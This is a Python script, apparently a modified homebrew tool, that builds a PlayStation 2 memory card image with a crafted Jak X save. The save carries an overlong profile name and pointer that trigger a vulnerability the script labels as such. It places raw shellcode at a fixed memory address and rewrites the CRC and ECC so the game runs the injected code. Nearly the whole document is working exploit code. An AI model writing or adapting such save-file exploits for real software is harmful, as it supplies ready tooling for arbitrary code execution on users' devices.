# Based on original code by gezine (Luac0re: https://github.com/Gezine/Luac0re), modified.
# craft_ultrac0re.py <shellcode.bin> <out.card>
# savecraft Jak X: RAW shellcode in-place at 0x71CAF0,
# profile-name + ptr (the vuln) at header 0x4C / body 0x50, shellcode_addr at header 0x68, CRC at header 0x4.
# No decoder, no encoding. Build the shellcode at -addr 0x71CAF0.
import struct, zlib, sys

# --- values of the savecraft Jak X (loads at 0x71C4C0) ---
PROFILE_NAME = b"UltraC0re00000000000"             # direct name (no ljust)
SHELLCODE_PTR = 0x723128 - 0x34                    # = 0x7230F4 (vuln: ptr = $v1)
NAME_AND_PTR = PROFILE_NAME + struct.pack("<I", SHELLCODE_PTR)   # name + 4 ptr bytes
assert len(NAME_AND_PTR) <= 0x1C, "name+ptr overflows past header 0x68"
SHELLCODE_ADDR = 0x71C8C0         # body base (guest) = our save load 0x71C4C0 + 0x400
SHELLCODE_BODY_OFFSET = 0x230     # shellcode at body+0x230
RUN_ADDR = SHELLCODE_ADDR + SHELLCODE_BODY_OFFSET  # 0x71CAF0 -> BUILD here, and header[0x68]
HEADER_SIZE = 0x400
BODY_SIZE = 0x6400
PROFILE_NAME_HEADER_OFF = 0x4C
PROFILE_NAME_BODY_OFF = 0x50
SHELLCODE_ADDR_HEADER_OFF = 0x68
CRC_HEADER_OFF = 0x4

shellcode = open(sys.argv[1], "rb").read(); out_card = sys.argv[2]
assert SHELLCODE_BODY_OFFSET + len(shellcode) < BODY_SIZE, "shellcode too large for the body 0x6400"
print(f"shellcode {len(shellcode)}B in-place at body+{SHELLCODE_BODY_OFFSET:#x} (guest {RUN_ADDR:#x}) -> build at {RUN_ADDR:#x}")

# --- read/write of our VMC0.card (FAT chain), like craft_raw ---
RAW = bytearray(open("VMC0.card", "rb").read()); PHYS = 528
L = bytearray()
for p in range(len(RAW) // PHYS): L += RAW[p * PHYS:p * PHYS + 512]
CS = 1024
def rc(n): return bytes(L[n * CS:(n + 1) * CS])
sb = L[:0x200]; alloc_off, = struct.unpack_from("<I", sb, 0x34); ifc = struct.unpack_from("<32I", sb, 0x50)
def fat(k):
    i1 = k // 256
    return struct.unpack_from("<I", rc(struct.unpack_from("<I", rc(ifc[i1 // 256]), (i1 % 256) * 4)[0] & 0x7fffffff), (k % 256) * 4)[0]
def chain(st):
    o = []; k = st
    while k != 0x7fffffff and len(o) < 9000:
        o.append(k); e = fat(k)
        if not (e & 0x80000000): break
        k = e & 0x7fffffff
    return o
ch = chain(847); s = bytearray()
for k in ch: s += L[(alloc_off + k) * CS:(alloc_off + k + 1) * CS]
s = s[:HEADER_SIZE * 2 + BODY_SIZE]   # 27648 = header + body + header
assert len(s) == HEADER_SIZE * 2 + BODY_SIZE

# --- split header / body (preserves the original structure) ---
header = bytearray(s[:HEADER_SIZE])
body = bytearray(s[HEADER_SIZE:HEADER_SIZE + BODY_SIZE])

# --- modifications ---
header[PROFILE_NAME_HEADER_OFF:PROFILE_NAME_HEADER_OFF + len(NAME_AND_PTR)] = NAME_AND_PTR
body[PROFILE_NAME_BODY_OFF:PROFILE_NAME_BODY_OFF + len(NAME_AND_PTR)] = NAME_AND_PTR
header[SHELLCODE_ADDR_HEADER_OFF:SHELLCODE_ADDR_HEADER_OFF + 4] = struct.pack("<I", RUN_ADDR)
body[SHELLCODE_BODY_OFFSET:SHELLCODE_BODY_OFFSET + len(shellcode)] = shellcode
crc = zlib.crc32(bytes(body)) & 0xffffffff
header[CRC_HEADER_OFF:CRC_HEADER_OFF + 4] = struct.pack("<I", crc)

# --- rebuild: header + body + header ---
s = bytearray(header) + bytearray(body) + bytearray(header)
assert len(s) == HEADER_SIZE * 2 + BODY_SIZE

# --- rewrite into the VMC0.card ---
off = 0
for k in ch:
    seg = s[off:off + CS]
    if not seg: break
    L[(alloc_off + k) * CS:(alloc_off + k) * CS + len(seg)] = seg; off += CS
out = bytearray()
PT = [bin(b).count("1") & 1 for b in range(256)]; CP = [0] * 256
for b in range(256):
    cp = 0
    for msk, bit in [(0x55, 0x01), (0x33, 0x02), (0x0f, 0x04), (0xaa, 0x10), (0xcc, 0x20), (0xf0, 0x40)]:
        if bin(b & msk).count("1") & 1: cp |= bit
    CP[b] = cp
def ecc(c):
    col = 0x77; lp0 = 0x7f; lp1 = 0x7f
    for i in range(128):
        bb = c[i]; col ^= CP[bb]
        if PT[bb]: lp0 ^= (~i) & 0x7f; lp1 ^= i & 0x7f
    return bytes([col, lp0 & 0x7f, lp1 & 0x7f])
for p in range(len(L) // 512):
    page = bytes(L[p * 512:p * 512 + 512]); sp = bytearray(16)
    for ci in range(4): sp[ci * 3:ci * 3 + 3] = ecc(page[ci * 128:(ci + 1) * 128])
    sp[12:16] = RAW[p * PHYS + 512 + 12:p * PHYS + 512 + 16]
    out += page + sp
open(out_card, "wb").write(out)
print(f"wrote {out_card} (CRC body={crc:#x})")
